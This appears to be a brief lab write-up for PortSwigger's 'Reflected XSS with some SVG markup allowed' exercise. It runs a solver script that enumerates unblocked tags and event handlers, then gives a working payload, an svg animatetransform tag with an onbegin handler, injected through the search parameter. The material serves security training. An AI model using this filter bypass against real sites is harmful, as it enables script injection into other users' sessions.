# Reflected XSS with some SVG markup allowed

https://portswigger.net/web-security/cross-site-scripting/contexts/lab-some-svg-markup-allowed

## Exploit

1. `python portswigger/labs/xss/reflected-blocked-all-but-svg/solve.py <lab-url>`
   prints the tags that are not blocked and, per tag, the event handlers that are not blocked (expect `<svg>`, `<animatetransform>` and `onbegin`).
2. Build a payload from an allowed tag + event: `<svg><animatetransform onbegin=alert(1)>` (onbegin fires on load, no interaction).
3. Load `/?search=<svg><animatetransform onbegin=alert(1)>` in the lab browser.
